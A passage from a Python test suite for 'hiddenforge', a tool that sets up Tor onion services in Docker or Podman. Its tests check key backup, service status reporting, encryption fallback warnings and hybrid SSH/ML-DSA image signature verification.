    backup = shlex.split(next(ln for ln in lines if " backup " in ln))
    assert backup[:len(who) + 1] == [*who, "hiddenforge"]
    args = backup[len(who) + 2:]
    assert args == ["--keys", "./my keys", "--out", "./keys-backup.tar.age"]
    parsed = hf.build_parser().parse_args(["backup", *args])
    assert parsed.keys == "./my keys" and parsed.out == "./keys-backup.tar.age"
    restore = shlex.split(next(ln for ln in lines if " restore " in ln))
    assert restore[0] == "hiddenforge"
    parsed = hf.build_parser().parse_args(restore[1:])
    assert parsed.input == "./keys-backup.tar.age" and parsed.keys == "./my keys"
    # the uninstall warning points at the backup, and no line still says to copy the keys
    assert "see \"Back up the keys\" above" in text
    assert "copy ./my keys" not in text


@pytest.mark.parametrize("host, loopback", [
    ("localhost", True), ("LocalHost", True), ("127.0.0.1", True), ("127.1.2.3", True),
    ("web", False), ("127.0.0.256", False), ("10.0.0.5", False), ("localhost.example", False),
    ("127.0.0", False)])
def test_setup_warns_about_a_backend_host_that_is_the_tor_container(
        hf, tmp_path, capsys, host, loopback):
    """localhost, 127.0.0.1 and ::1 reach the Tor container itself, never another container:
    the setup is valid and is written, with the warning on stderr (stdout stays one document
    under --json)."""
    rc = hf.main(["setup", "--backend", f"{host}:80", "-o", str(tmp_path), "--json"])
    cap = capsys.readouterr()
    assert rc == 0 and json.loads(cap.out)["ok"] is True
    assert ("warning: backend host " + host in cap.err) is loopback
    if loopback:
        assert "not your app" in cap.err and cap.err.count("\n") == 1
        assert f'"80:{host}:80"' in (tmp_path / "compose.service.yml").read_text()


def test_the_loopback_warning_names_the_service_of_each_mapping(hf, tmp_path, capsys):
    hf.main(["setup", "--service", "a:80:web:80", "--service", "b:81:127.0.0.1:8080",
             "-o", str(tmp_path), "--json"])
    err = capsys.readouterr().err
    assert "warning: backend host 127.0.0.1 (service b)" in err and "service a" not in err


def test_podman_deploy_sh_prints_the_command_that_reads_the_address(hf, tmp_path, capsys):
    hf.main(["setup", "--backend", "web:80", "--name", "blog", "--runtime", "podman",
             "--keys", "./tor-keys", "-o", str(tmp_path), "--json"])
    capsys.readouterr()
    sh = (tmp_path / "deploy.sh").read_text()
    line = next(ln.strip() for ln in sh.splitlines()
                if ln.strip().startswith("printf") and "hiddenforge show" in ln)
    # the printed line, with the shell's own quoting resolved, is a runnable command
    out = subprocess.run(["bash", "-c", line], env={**os.environ, "svc": "blog"},
                         capture_output=True, text=True, check=True).stdout
    assert out == "  hiddenforge show --container tor --keys ./tor-keys --name blog\n"


def test_setup_next_steps_put_compose_yml_where_deploy_sh_reads_it(hf, tmp_path, capsys):
    out = tmp_path / "my deploy"
    hf.main(["setup", "--backend", "web:80", "-o", str(out)])
    text = capsys.readouterr().out
    assert f"in {out}/ next to these files" in text and "your own compose.yml" in text
    assert f"cd '{out}' && ./deploy.sh" in text
    assert f"cd '{out}' && docker compose -f compose.yml -f compose.service.yml up -d" in text
    # the generated README says the same, from inside the folder
    assert "Put your own compose.yml" in (out / "README.txt").read_text()


def test_setup_next_steps_in_the_current_folder_need_no_cd(hf, tmp_path, capsys, monkeypatch):
    monkeypatch.chdir(tmp_path)
    hf.main(["setup", "--backend", "web:80", "-o", "."])
    text = capsys.readouterr().out
    assert "in this folder next to these files" in text
    assert "3. ./deploy.sh" in text and "cd " not in text


# ─────────────────────────────────────────────────────────────────────────────
# exit-code contract
# ─────────────────────────────────────────────────────────────────────────────

# ─────────────────────────────────────────────────────────────────────────────
# setup golden snapshots (lock the emitted contract output)
# ─────────────────────────────────────────────────────────────────────────────

def test_setup_output_matches_golden(hf, tmp_path, capsys):
    rc = hf.main(["setup", "--backend", "web:80", "--name", "blog",
                  "--keys", "./tor-keys", "-o", str(tmp_path), "--json"])
    assert rc == 0
    capsys.readouterr()
    for name in ("compose.service.yml", "deploy.sh", "README.txt"):
        expected = (REPO / "tests" / "golden_setup" / name).read_text()
        got = (tmp_path / name).read_text()
        assert got == expected, (
            f"{name} drifted from tests/golden_setup/{name}; regenerate the golden "
            "if the change is intended"
        )


# ─────────────────────────────────────────────────────────────────────────────
# status (docker/podman inspect + healthcheck mapping)
# ─────────────────────────────────────────────────────────────────────────────

def test_status_ready_maps_healthcheck_fields(hf, tmp_path, capsys, monkeypatch):
    os.chmod(tmp_path, 0o700)
    _write_service(tmp_path, "app", VECTOR_PUB_HEX, VECTOR_ONION)
    monkeypatch.setattr(hf, "_docker_inspect", lambda c: (
        {"State": {"Running": True, "Health": {"Status": "healthy"},
                   "StartedAt": "2026-01-01T00:00:00Z"},
         "RestartCount": 2}, None))
    monkeypatch.setattr(hf, "_resolve_container", lambda c: "cid")
    monkeypatch.setattr(hf, "_docker_exec_json", lambda c, a: {
        "tor_bootstrapped": True, "hidden_service_published": True,
        "vanguards": True, "reason": None,
        "services": [{"name": "app", "address": VECTOR_ONION, "published": True}]})
    monkeypatch.setattr(hf, "_inspect", lambda c: {})
    rc = hf.main(["status", "--container", "tor", "--keys", str(tmp_path), "--json"])
    assert rc == 0
    doc = json.loads(capsys.readouterr().out)
    assert doc["ready"] is True
    assert doc["tor_bootstrapped"] is True
    assert doc["vanguards"] is True
    assert doc["address"] == VECTOR_ONION
    assert doc["restarts"] == 2
    assert doc["dropped_mappings"] == []


def test_status_not_ready_exits_4(hf, tmp_path, capsys, monkeypatch):
    os.chmod(tmp_path, 0o700)
    monkeypatch.setattr(hf, "_docker_inspect", lambda c: (
        {"State": {"Running": True, "Health": {"Status": "starting"},
                   "StartedAt": "2026-01-01T00:00:00Z"}, "RestartCount": 0}, None))
    monkeypatch.setattr(hf, "_resolve_container", lambda c: "cid")
    monkeypatch.setattr(hf, "_docker_exec_json", lambda c, a: None)
    monkeypatch.setattr(hf, "_inspect", lambda c: {})
    rc = hf.main(["status", "--container", "tor", "--keys", str(tmp_path), "--json"])
    assert rc == hf.EXIT_NOT_READY
    assert json.loads(capsys.readouterr().out)["ready"] is False


def test_a_starting_engine_does_not_hold_back_a_ready_service(
        hf, tmp_path, capsys, monkeypatch):
    """Measured under Podman without a systemd user session: healthchecks run
    from systemd timers there, so the engine said "starting" for good while the
    service was ready, and `status` could never say ready. The probe `status`
    runs is the identical script, so it stands in until the engine has a
    result of its own."""
    os.chmod(tmp_path, 0o700)
    _write_service(tmp_path, "app", VECTOR_PUB_HEX, VECTOR_ONION)
    monkeypatch.setattr(hf, "_docker_inspect", lambda c: (
        {"State": {"Running": True, "Health": {"Status": "starting"}},
         "RestartCount": 0}, None))
    monkeypatch.setattr(hf, "_resolve_container", lambda c: "cid")
    monkeypatch.setattr(hf, "_docker_exec_json", lambda c, a: {
        "tor_bootstrapped": True, "hidden_service_published": True,
        "vanguards": True, "reason": None, "ready": True,
        "services": [{"name": "app", "address": VECTOR_ONION, "published": True}]})
    monkeypatch.setattr(hf, "_inspect", lambda c: {})
    rc = hf.main(["status", "--container", "tor", "--keys", str(tmp_path), "--json"])
    doc = json.loads(capsys.readouterr().out)
    assert rc == 0 and doc["ready"] is True, doc


def test_a_starting_engine_and_a_failing_probe_is_not_ready_and_says_why(
        hf, tmp_path, capsys, monkeypatch):
    os.chmod(tmp_path, 0o700)
    _write_service(tmp_path, "app", VECTOR_PUB_HEX, VECTOR_ONION)
    monkeypatch.setattr(hf, "_docker_inspect", lambda c: (
        {"State": {"Running": True, "Health": {"Status": "starting"}},
         "RestartCount": 0}, None))
    monkeypatch.setattr(hf, "_resolve_container", lambda c: "cid")
    monkeypatch.setattr(hf, "_docker_exec_json", lambda c, a: {
        "ready": False, "reason": "bootstrap not at 100%",
        "services": [{"name": "app", "address": VECTOR_ONION, "published": True}]})
    monkeypatch.setattr(hf, "_inspect", lambda c: {})
    rc = hf.main(["status", "--container", "tor", "--keys", str(tmp_path), "--json"])
    doc = json.loads(capsys.readouterr().out)
    assert rc == hf.EXIT_NOT_READY and doc["reason"] == "bootstrap not at 100%"


def test_status_names_an_inconsistent_key_set_as_the_reason(hf, tmp_path, capsys,
                                                            monkeypatch):
    """Waiting never fixes a hostname that disagrees with its key, so the reason
    must say so rather than "not published yet"."""
    keys = _inconsistent_volume(tmp_path)
    monkeypatch.setattr(hf, "_docker_inspect", lambda c: (
        {"State": {"Running": True, "Health": {"Status": "healthy"}},
         "RestartCount": 0}, None))
    monkeypatch.setattr(hf, "_resolve_container", lambda c: "cid")
    monkeypatch.setattr(hf, "_docker_exec_json", lambda c, a: None)
    monkeypatch.setattr(hf, "_inspect", lambda c: {})
    rc = hf.main(["status", "--container", "tor", "--keys", str(keys), "--json"])
    doc = json.loads(capsys.readouterr().out)
    assert rc == hf.EXIT_NOT_READY
    assert "restore the whole directory" in doc["reason"]


def test_status_is_ready_under_rootless_podman(hf, tmp_path, capsys, monkeypatch):
    """Measured live with podman-compose.yml: the service was up with 11
    established introduction points, and `status` could never say ready.
    Three causes, all reproduced here: the healthcheck must run as the tor user
    (`hiddenforge healthcheck` drops to it; root cannot reach the socket
    without DAC_OVERRIDE), the host cannot read the
    subuid-owned key directory so every address was None, and Podman had no
    health status because no healthcheck had run."""
    keys = tmp_path / "tor-keys"
    (keys / "app").mkdir(parents=True)
    os.chmod(keys / "app", 0o000)              # the subuid-owned directory
    asked = []

    def exec_json(container, argv):
        asked.append(argv)
        if argv == [hf.HF_IN_IMAGE, "inspect", "--json"]:
            return {"ok": True, "hostnames": {"app": VECTOR_ONION}}
        if argv != [hf.HF_IN_IMAGE, "healthcheck", "--json"]:
            return None
        return {"ready": True, "reason": None, "tor_bootstrapped": True,
                "hidden_service_published": True, "vanguards": True,
                "services": [{"name": "app", "address": VECTOR_ONION,
                              "published": True}]}

    monkeypatch.setattr(hf, "_docker_inspect", lambda c: (
        {"State": {"Running": True}, "RestartCount": 0}, None))    # no Health at all
    monkeypatch.setattr(hf, "_resolve_container", lambda c: "cid")
    monkeypatch.setattr(hf, "_docker_exec_json", exec_json)
    monkeypatch.setattr(hf, "_inspect", lambda c: {})
    try:
        rc = hf.main(["status", "--container", "tor", "--keys", str(keys), "--json"])
    finally:
        os.chmod(keys / "app", 0o700)
    doc = json.loads(capsys.readouterr().out)
    assert [hf.HF_IN_IMAGE, "healthcheck", "--json"] in asked
    assert doc["address"] == VECTOR_ONION
    assert rc == 0 and doc["ready"] is True, doc


def test_an_engine_health_status_is_still_believed_over_the_probe(hf, tmp_path,
                                                                  capsys, monkeypatch):
    """The fallback is for NO status. An engine that says unhealthy is not
    overruled by a single probe that happened to pass."""
    _write_service(tmp_path, "app", VECTOR_PUB_HEX, VECTOR_ONION)
    monkeypatch.setattr(hf, "_docker_inspect", lambda c: (
        {"State": {"Running": True, "Health": {"Status": "unhealthy"}},
         "RestartCount": 0}, None))
    monkeypatch.setattr(hf, "_resolve_container", lambda c: "cid")
    monkeypatch.setattr(hf, "_docker_exec_json", lambda c, a: {
        "ready": True, "reason": None, "hidden_service_published": True,
        "services": [{"name": "app", "address": VECTOR_ONION, "published": True}]})
    monkeypatch.setattr(hf, "_inspect", lambda c: {})
    rc = hf.main(["status", "--container", "tor", "--keys", str(tmp_path), "--json"])
    doc = json.loads(capsys.readouterr().out)
    assert rc == hf.EXIT_NOT_READY and doc["ready"] is False


def test_a_stale_healthy_engine_does_not_outvote_a_failing_probe(hf, tmp_path, capsys,
                                                                  monkeypatch):
    """Docker re-runs the healthcheck every 60s and needs three failures to say
    unhealthy, so "healthy" can be minutes old. With Vanguards dead, `status`
    answered ready: true beside a reason saying the addon was NOT running."""
    _write_service(tmp_path, "app", VECTOR_PUB_HEX, VECTOR_ONION)
    (tmp_path / "app.onion").write_text(VECTOR_ONION + "\n")
    monkeypatch.setattr(hf, "_docker_inspect", lambda c: (
        {"State": {"Running": True, "Health": {"Status": "healthy"}},
         "RestartCount": 0}, None))
    monkeypatch.setattr(hf, "_resolve_container", lambda c: "cid")
    monkeypatch.setattr(hf, "_docker_exec_json", lambda c, a: {
        "ready": False, "vanguards": False, "hidden_service_published": True,
        "reason": "Tor is serving but the Vanguards addon is NOT running",
        "services": [{"name": "app", "address": VECTOR_ONION, "published": True}]})
    monkeypatch.setattr(hf, "_inspect", lambda c: {})
    rc = hf.main(["status", "--container", "tor", "--keys", str(tmp_path), "--json"])
    doc = json.loads(capsys.readouterr().out)
    assert rc == hf.EXIT_NOT_READY and doc["ready"] is False
    assert "Vanguards" in doc["reason"]


def test_no_opinion_at_all_is_not_ready(hf, tmp_path, capsys, monkeypatch):
    _write_service(tmp_path, "app", VECTOR_PUB_HEX, VECTOR_ONION)
    monkeypatch.setattr(hf, "_docker_inspect", lambda c: (
        {"State": {"Running": True}, "RestartCount": 0}, None))
    monkeypatch.setattr(hf, "_resolve_container", lambda c: "cid")
    monkeypatch.setattr(hf, "_docker_exec_json", lambda c, a: None)
    monkeypatch.setattr(hf, "_inspect", lambda c: {})
    rc = hf.main(["status", "--container", "tor", "--keys", str(tmp_path), "--json"])
    assert rc == hf.EXIT_NOT_READY


def test_status_surfaces_dropped_mappings(hf, tmp_path, capsys, monkeypatch):
    """A mapping that never made it into the torrc must be visible in status."""
    os.chmod(tmp_path, 0o700)
    monkeypatch.setattr(hf, "_docker_inspect", lambda c: (
        {"State": {"Running": True, "Health": {"Status": "healthy"},
                   "StartedAt": "x"}, "RestartCount": 0}, None))
    monkeypatch.setattr(hf, "_resolve_container", lambda c: "cid")
    monkeypatch.setattr(hf, "_docker_exec_json", lambda c, a: None)
    monkeypatch.setattr(hf, "_inspect", lambda c: {"dropped_mappings":
                        "BAD_TOR_SERVICE_HOSTS: no valid port mappings; service dropped\n"})
    rc = hf.main(["status", "--container", "tor", "--keys", str(tmp_path), "--json"])
    assert rc == hf.EXIT_NOT_READY
    doc = json.loads(capsys.readouterr().out)
    assert doc["dropped_mappings"] == [
        "BAD_TOR_SERVICE_HOSTS: no valid port mappings; service dropped"]


def test_status_uninspectable_container_exits_2(hf, tmp_path, capsys, monkeypatch):
    monkeypatch.setattr(hf, "_docker_inspect", lambda c: (None, "not found"))
    rc = hf.main(["status", "--container", "nope", "--keys", str(tmp_path), "--json"])
    assert rc == hf.EXIT_USAGE
    assert json.loads(capsys.readouterr().out)["running"] is False


def test_engine_override(hf, monkeypatch):
    monkeypatch.setenv("HIDDENFORGE_ENGINE", "podman")
    assert hf._engine() == "podman"
    monkeypatch.setenv("HIDDENFORGE_ENGINE", "docker")
    assert hf._engine() == "docker"
    monkeypatch.delenv("HIDDENFORGE_ENGINE")
    assert hf._engine() in ("docker", "podman", None)


# ─────────────────────────────────────────────────────────────────────────────
# verify-image / sbom
# ─────────────────────────────────────────────────────────────────────────────

def _sigdir(tmp_path, digest="sha256:" + "ab" * 32):
    d = tmp_path / "sig"
    d.mkdir()
    (d / "hiddenforge.digest").write_text(digest)
    (d / "allowed-signers").write_text("x")
    (d / "hiddenforge.digest.sig").write_text("x")
    (d / "sambent-mldsa.pub").write_text("x")
    (d / "hiddenforge.digest.mldsa").write_text("x")
    return d


def test_verify_image_ok(hf, tmp_path, capsys, monkeypatch):
    d = _sigdir(tmp_path)
    monkeypatch.setattr(hf, "_resolve_registry_digest", lambda i: ("sha256:" + "ab" * 32, None))
    monkeypatch.setattr(hf, "_verify_ssh_signature", lambda *a: (True, "Good"))
    monkeypatch.setattr(hf, "_verify_mldsa_signature", lambda *a: (True, "ok"))
    rc = hf.main(["verify-image", "example/img:1", "--sigdir", str(d), "--json"])
    assert rc == 0
    doc = json.loads(capsys.readouterr().out)
    assert doc["digest_match"] is True and doc["ssh_fido2"] is True
    assert doc["trust_anchor"] == "pinned"


def test_verify_image_digest_mismatch_fails(hf, tmp_path, capsys, monkeypatch):
    d = _sigdir(tmp_path)
    monkeypatch.setattr(hf, "_resolve_registry_digest", lambda i: ("sha256:deadbeef", None))
    monkeypatch.setattr(hf, "_verify_ssh_signature", lambda *a: (True, "Good"))
    monkeypatch.setattr(hf, "_verify_mldsa_signature", lambda *a: (None, "n/a"))
    rc = hf.main(["verify-image", "example/img:1", "--sigdir", str(d), "--json"])
    assert rc == hf.EXIT_FAIL
    doc = json.loads(capsys.readouterr().out)
    assert doc["digest_match"] is False
    assert any("registry" in f for f in doc["failures"])


def test_verify_image_bad_sigdir_exit_2(hf, tmp_path, capsys):
    rc = hf.main(["verify-image", "--sigdir", str(tmp_path / "nope"), "--json"])
    assert rc == hf.EXIT_USAGE


def test_verify_image_skip_registry(hf, tmp_path, capsys, monkeypatch):
    d = _sigdir(tmp_path)
    monkeypatch.setattr(hf, "_verify_ssh_signature", lambda *a: (True, "Good"))
    monkeypatch.setattr(hf, "_verify_mldsa_signature", lambda *a: (True, "ok"))
    rc = hf.main(["verify-image", "--sigdir", str(d), "--skip-registry", "--json"])
    assert rc == 0
    doc = json.loads(capsys.readouterr().out)
    assert doc["digest_match"] is None


def test_sbom_writes_normalised_spdx(hf, tmp_path, capsys, monkeypatch):
    import subprocess as sp
    fake = {"packages": [{"name": "a"}, {"name": "b"}],
            "creationInfo": {"created": "2020-01-01T00:00:00Z"},
            "documentNamespace": "random"}
    monkeypatch.setattr(hf, "_engine", lambda: "docker")
    monkeypatch.setattr(hf, "_run", lambda cmd, **kw: sp.CompletedProcess(
        cmd, 0, json.dumps(fake), ""))
    out = tmp_path / "sbom.json"
    rc = hf.main(["sbom", "--image", "example/img:1", "--out", str(out), "--json"])
    assert rc == 0
    doc = json.loads(capsys.readouterr().out)
    assert doc["packages"] == 2
    written = json.loads(out.read_text())
    assert written["documentNamespace"] == "https://sambent.dev/sbom/hiddenforge"
    assert "created" not in written["creationInfo"]


def test_sbom_zero_packages_fails(hf, tmp_path, capsys, monkeypatch):
    import subprocess as sp
    monkeypatch.setattr(hf, "_engine", lambda: "docker")
    monkeypatch.setattr(hf, "_run", lambda cmd, **kw: sp.CompletedProcess(
        cmd, 0, json.dumps({"packages": []}), ""))
    rc = hf.main(["sbom", "--out", str(tmp_path / "s.json"), "--json"])
    assert rc == hf.EXIT_FAIL


def test_run_times_out_instead_of_hanging(hf):
    proc = hf._run(["sleep", "30"], timeout=1)
    assert proc.returncode == 124
    assert "timed out" in proc.stderr


def test_write_text_nofollow_refuses_symlink_target(hf, tmp_path):
    """A symlink planted at an output path must not have its target truncated."""
    target = tmp_path / "target"
    target.write_text("original")
    link = tmp_path / "link"
    link.symlink_to(target)
    with pytest.raises(OSError):
        hf._write_text_nofollow(link, "overwrite")
    assert target.read_text() == "original"


def test_write_text_nofollow_sets_mode(hf, tmp_path):
    p = tmp_path / "f"
    hf._write_text_nofollow(p, "x", 0o755)
    assert p.read_text() == "x"
    assert stat.S_IMODE(os.stat(p).st_mode) == 0o755


def test_harden_streams_reconfigures_both(hf, monkeypatch):
    calls = []

    class S:
        def reconfigure(self, **kw):
            calls.append(kw)

    monkeypatch.setattr(hf.sys, "stdout", S())
    monkeypatch.setattr(hf.sys, "stderr", S())
    hf._harden_streams()
    assert calls == [{"errors": "backslashreplace"}, {"errors": "backslashreplace"}]


def test_harden_streams_tolerates_streams_without_reconfigure(hf, monkeypatch):
    monkeypatch.setattr(hf.sys, "stdout", object())
    monkeypatch.setattr(hf.sys, "stderr", object())
    hf._harden_streams()   # must not raise


def test_aead_preferred_reports_aead(hf, monkeypatch):
    import subprocess as sp
    monkeypatch.setattr(hf.subprocess, "run",
                        lambda cmd, **kw: sp.CompletedProcess(cmd, 0, b"CIPHERTEXT", b""))
    data, mode = hf._encrypt_bytes("gpg", b"secret", "pw")
    assert data == b"CIPHERTEXT" and mode == "aead"


def test_aead_fallback_warns_and_reports_cfb(hf, capsys, monkeypatch):
    """A CFB+MDC downgrade must not happen silently."""
    import subprocess as sp

    def fake_run(cmd, **kw):
        if "--force-aead" in cmd:
            return sp.CompletedProcess(cmd, 2, b"", b'gpg: invalid option "--force-aead"')
        return sp.CompletedProcess(cmd, 0, b"CIPHERTEXT", b"")

    monkeypatch.setattr(hf.subprocess, "run", fake_run)
    data, mode = hf._encrypt_bytes("gpg", b"secret", "pw")
    assert data == b"CIPHERTEXT" and mode == "cfb"
    assert "NOT AEAD" in capsys.readouterr().err


def test_require_aead_refuses_the_fallback(hf, monkeypatch):
    """--require-aead turns the downgrade into a hard error."""
    import subprocess as sp

    def fake_run(cmd, **kw):
        if "--force-aead" in cmd:
            return sp.CompletedProcess(cmd, 2, b"", b'gpg: invalid option "--force-aead"')
        return sp.CompletedProcess(cmd, 0, b"CIPHERTEXT", b"")

    monkeypatch.setattr(hf.subprocess, "run", fake_run)
    with pytest.raises(ValueError, match="require-aead"):
        hf._encrypt_bytes("gpg", b"secret", "pw", require_aead=True)


def test_age_paths_fail_cleanly_not_silently(hf, monkeypatch):
    """age cannot be used with a passphrase file, and needs a real TTY."""
    with pytest.raises(ValueError, match="age does not use --passphrase-file"):
        hf._encrypt_bytes("age", b"x", "pw")
    monkeypatch.setattr(sys, "stdin", type("S", (), {"isatty": lambda self: False})())
    with pytest.raises(ValueError, match="interactive TTY"):
        hf._encrypt_bytes("age", b"x", None)
    with pytest.raises(ValueError, match="interactive TTY"):
        hf._decrypt_bytes("age", b"x", None)


def test_no_tool_error_hints_host_when_in_container(hf, monkeypatch):
    monkeypatch.setattr(hf, "_in_container", lambda: True)
    assert "HOST" in hf._no_tool_error()
    monkeypatch.setattr(hf, "_in_container", lambda: False)
    assert "HOST" not in hf._no_tool_error()


def test_exit_codes_are_documented(hf):
    m = hf.build_manifest()
    for code in ("0", "1", "2", "3", "4", "130"):
        assert code in m["exit_codes"]
    assert m["exit_codes"]["4"].startswith("not ready")


# ─────────────────────────────────────────────────────────────────────────────
# verify-image: half a hybrid signature is not a verified image
# ─────────────────────────────────────────────────────────────────────────────

DIGEST = b"sha256:" + b"a" * 64 + b"\n"


def _signature_set(tmp_path, *, pub=True, sig=True):
    d = tmp_path / "signatures"
    d.mkdir()
    (d / "hiddenforge.digest").write_bytes(DIGEST)
    (d / "allowed-signers").write_text("sam@sambent.com ssh-ed25519 AAAA\n")
    (d / "hiddenforge.digest.sig").write_text("-----BEGIN SSH SIGNATURE-----\n")
    if pub:
        # The real, pinned key: a stand-in would now be refused for not being it.
        shutil.copy(REPO / "signatures" / "sambent-mldsa.pub", d / "sambent-mldsa.pub")
    if sig:
        # Well-formed (pqsign's magic, the FIPS 204 length) but not a valid
        # signature over anything.
        (d / "hiddenforge.digest.mldsa").write_bytes(b"PQSIGN_MLDSA65_G" + b"\x00" * 3309)
    return d


def test_a_stripped_mldsa_public_key_is_a_failure_not_a_shrug(hf, tmp_path):
    """The signature is one half of a hybrid scheme. Treating a missing half as
    "nothing to report" lets an attacker downgrade it to a single classical
    signature by deleting one file, while the tool still prints VERIFIED."""
    sigdir = _signature_set(tmp_path, pub=False)
    verdict, detail = hf._verify_mldsa_signature(sigdir, DIGEST)
    assert verdict is False
    assert "has been altered" in detail


def test_a_stripped_mldsa_signature_is_a_failure_too(hf, tmp_path):
    sigdir = _signature_set(tmp_path, sig=False)
    verdict, detail = hf._verify_mldsa_signature(sigdir, DIGEST)
    assert verdict is False
    assert "has been altered" in detail


def test_a_signature_set_with_no_post_quantum_half_is_not_checked(hf, tmp_path):
    """An older set that never had one. Not a failure, but not silently fine
    either: the caller is told it was not checked."""
    sigdir = _signature_set(tmp_path, pub=False, sig=False)
    verdict, detail = hf._verify_mldsa_signature(sigdir, DIGEST)
    assert verdict is None
    assert "carries no ML-DSA signature" in detail


def test_a_missing_verifier_is_reported_as_not_checked(hf, tmp_path, monkeypatch):
    sigdir = _signature_set(tmp_path)
    monkeypatch.setattr(hf.shutil, "which",
                        lambda name: None if name == "pqsign" else "/usr/bin/" + name)
    monkeypatch.setattr(hf, "_openssl_mldsa", lambda level: (False, "OpenSSL 3.0.13"))
    verdict, detail = hf._verify_mldsa_signature(sigdir, DIGEST)
    assert verdict is None
    assert "NOT checked" in detail
    assert "OpenSSL 3.0.13 cannot do ML-DSA-65" in detail


def test_an_old_openssl_is_named_once_not_twice(hf, tmp_path, monkeypatch):
    """`openssl version` repeats its number in a "(Library: ...)" tail."""
    sigdir = _signature_set(tmp_path)
    monkeypatch.setattr(hf.shutil, "which",
                        lambda n: None if n == "pqsign" else "/usr/bin/" + n)
    monkeypatch.setattr(hf, "_run", lambda cmd, **kw: subprocess.CompletedProcess(
        cmd, 0, "OpenSSL 3.0.13 30 Jan 2024 (Library: OpenSSL 3.0.13 30 Jan 2024)\n"
        if cmd[1] == "version" else "", ""))
    verdict, detail = hf._verify_mldsa_signature(sigdir, DIGEST)
    assert verdict is None
    assert detail.count("3.0.13") == 1 and "OpenSSL 3.0.13 cannot do ML-DSA-65" in detail
    assert "Library" not in detail


def test_no_openssl_at_all_is_said_plainly(hf, tmp_path, monkeypatch):
    sigdir = _signature_set(tmp_path)
    monkeypatch.setattr(hf.shutil, "which", lambda n: None)
    verdict, detail = hf._verify_mldsa_signature(sigdir, DIGEST)
    assert verdict is None
    assert "openssl is not installed" in detail and "cannot do" not in detail


def _verify_with(hf, tmp_path, capsys, monkeypatch, ssh, pq, *flags):
    sigdir = _sigdir(tmp_path)
    monkeypatch.setattr(hf, "_verify_ssh_signature", lambda *a, **kw: ssh)
    monkeypatch.setattr(hf, "_verify_mldsa_signature", lambda *a, **kw: pq)
    rc = hf.main(["verify-image", "example.com/x:1", "--sigdir", str(sigdir),
                  "--skip-registry", "--json", *flags])
    return rc, json.loads(capsys.readouterr().out)["failures"]


NO_VERIFIER = (None, "neither OpenSSL 3.5+ (OpenSSL 3.0.13 cannot do ML-DSA-65) nor pqsign "
                     "is installed, so the ML-DSA signature was NOT checked")
NO_SIGNATURE = (None, "this signature set carries no ML-DSA signature")
NO_SSH = (None, "this signature set carries no SSH-FIDO2 signature")


def test_old_openssl_with_no_ssh_signature_does_not_suggest_a_flag_with_nothing_to_accept(
        hf, tmp_path, capsys, monkeypatch):
    """Nothing in the set was verified: --allow-classical-only would accept an SSH
    signature that is not there, --allow-pq-only an ML-DSA one that was not checked."""
    rc, failures = _verify_with(hf, tmp_path, capsys, monkeypatch, NO_SSH, NO_VERIFIER)
    text = "\n".join(failures)
    assert rc == hf.EXIT_FAIL
    assert "--allow-classical-only" not in text and "--allow-pq-only" not in text
    assert "install OpenSSL 3.5 or later (or pqsign)" in text
    assert "neither signature was verified" in failures


def test_old_openssl_with_a_verified_ssh_signature_offers_both_ways_out(
        hf, tmp_path, capsys, monkeypatch):
    rc, failures = _verify_with(hf, tmp_path, capsys, monkeypatch, (True, "Good"),
                                NO_VERIFIER)
    text = "\n".join(failures)
    assert rc == hf.EXIT_FAIL
    assert "install OpenSSL 3.5 or later" in text and "--allow-classical-only" in text


def test_no_ml_dsa_signature_in_the_set_is_not_cured_by_installing_openssl(
        hf, tmp_path, capsys, monkeypatch):
    _rc, failures = _verify_with(hf, tmp_path, capsys, monkeypatch, (True, "Good"),
                                NO_SIGNATURE)
    text = "\n".join(failures)
    assert "--allow-classical-only" in text and "install OpenSSL" not in text


def test_the_pq_only_opt_out_is_not_reported_as_a_surprise(hf, tmp_path, capsys, monkeypatch):
    """--allow-pq-only knowingly gave up the SSH half: the failure is that the half
    accepted instead was not verified, not that "neither" was."""
    rc, failures = _verify_with(hf, tmp_path, capsys, monkeypatch, NO_SSH, NO_VERIFIER,
                                "--allow-pq-only")
    assert rc == hf.EXIT_FAIL
    assert "neither signature was verified" not in failures
    assert any("--allow-pq-only accepts the ML-DSA signature alone" in f for f in failures)


def test_a_verified_ml_dsa_signature_still_offers_pq_only_for_a_missing_ssh_one(
        hf, tmp_path, capsys, monkeypatch):
    rc, failures = _verify_with(hf, tmp_path, capsys, monkeypatch, NO_SSH, (True, "ok"))
    assert rc == hf.EXIT_FAIL and any("--allow-pq-only" in f for f in failures)


def test_an_unchecked_half_never_prints_a_bare_verified(hf, tmp_path, monkeypatch,
                                                        capsys):
    """The one line an operator reads before trusting an image. "VERIFIED" must
    mean both halves were checked."""
    sigdir = _signature_set(tmp_path, pub=False, sig=False)
    monkeypatch.setattr(hf, "_verify_ssh_signature", lambda *a, **kw: (True, "ok"))
    rc = hf.main(["verify-image", "example.com/x:1", "--sigdir", str(sigdir),
                  "--skip-registry", "--allow-classical-only"])
    out = capsys.readouterr().out
    assert rc == 0
    assert "VERIFIED, BUT NOT COMPLETELY" in out
    assert "carries no ML-DSA signature" in out


def test_an_unchecked_half_is_refused_unless_explicitly_accepted(hf, tmp_path,
                                                                 monkeypatch, capsys):
    """Exit status is what a deploy script tests. Deleting both ML-DSA files used
    to leave it at 0, which reduced the hybrid scheme to one classical signature
    for every caller that did not also parse the JSON."""
    sigdir = _signature_set(tmp_path, pub=False, sig=False)
    monkeypatch.setattr(hf, "_verify_ssh_signature", lambda *a, **kw: (True, "ok"))
    rc = hf.main(["verify-image", "example.com/x:1", "--sigdir", str(sigdir),
                  "--skip-registry"])
    out = capsys.readouterr().out
    assert rc == hf.EXIT_FAIL
    assert "NOT VERIFIED" in out and "--allow-classical-only" in out


def test_a_fully_checked_image_says_verified_and_nothing_else(hf, tmp_path,
                                                              monkeypatch, capsys):
    """Guard against 'fixing' the above by qualifying every verdict."""
    sigdir = _signature_set(tmp_path)
    monkeypatch.setattr(hf, "_verify_ssh_signature", lambda *a, **kw: (True, "ok"))
    monkeypatch.setattr(hf, "_verify_mldsa_signature", lambda *a: (True, "ok"))
    monkeypatch.setattr(hf, "_resolve_registry_digest",
                        lambda i: (DIGEST.decode().strip(), None))
    rc = hf.main(["verify-image", "example.com/x:1", "--sigdir", str(sigdir)])
    lines = capsys.readouterr().out.strip().splitlines()
    assert rc == 0
    assert lines[-1] == "VERIFIED"


def test_skipping_the_registry_is_never_reported_as_complete(hf, tmp_path,
                                                             monkeypatch, capsys):
    """--skip-registry checks the signatures but never that the image in the
    registry is the one they cover, so the answer is qualified, not bare."""
    sigdir = _signature_set(tmp_path)
